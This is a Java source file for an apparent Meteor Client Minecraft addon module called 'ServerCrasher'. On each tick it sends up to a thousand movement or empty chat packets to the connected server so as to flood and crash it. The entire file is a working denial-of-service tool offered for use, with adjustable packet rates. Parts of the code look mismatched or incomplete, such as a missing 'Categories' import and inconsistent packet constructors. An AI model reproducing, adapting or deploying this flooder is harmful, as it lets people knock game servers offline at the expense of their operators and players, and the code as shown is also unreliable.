package com.example.addon.modules;

import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.meteorclient.settings.*;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.network.packet.c2s.play.PlayerMoveC2SPacket;
import net.minecraft.network.packet.c2s.play.ChatMessageC2SPacket;

public class ServerCrasher extends Module {
    private final SettingGroup sgGeneral = settings.getDefaultGroup();

    private final Setting<Integer> packetsPerTick = sgGeneral.add(new IntSetting.Builder()
        .name("packets-per-tick").description("Jumlah packet per tick.")
        .defaultValue(100).min(1).max(1000).build());

    private final Setting<Boolean> useMovePacket = sgGeneral.add(new BoolSetting.Builder()
        .name("use-move-packet").description("Gunakan move packet (lebih efektif).")
        .defaultValue(true).build());

    public ServerCrasher() {
        super(Categories.Misc, "server-crasher", "Flood server dengan packet.");
    }

    @EventHandler
    private void onTick(TickEvent.Post event) {
        if (mc.player == null || mc.getNetworkHandler() == null) return;

        for (int i = 0; i < packetsPerTick.get(); i++) {
            if (useMovePacket.get()) {
                mc.getNetworkHandler().sendPacket(new PlayerMoveC2SPacket.PositionAndOnGround(
                    mc.player.getX(), mc.player.getY(), mc.player.getZ(),
                    mc.player.isOnGround(), mc.player.horizontalCollision));
            } else {
                mc.getNetworkHandler().sendPacket(new ChatMessageC2SPacket(""));
            }
        }
    }
}
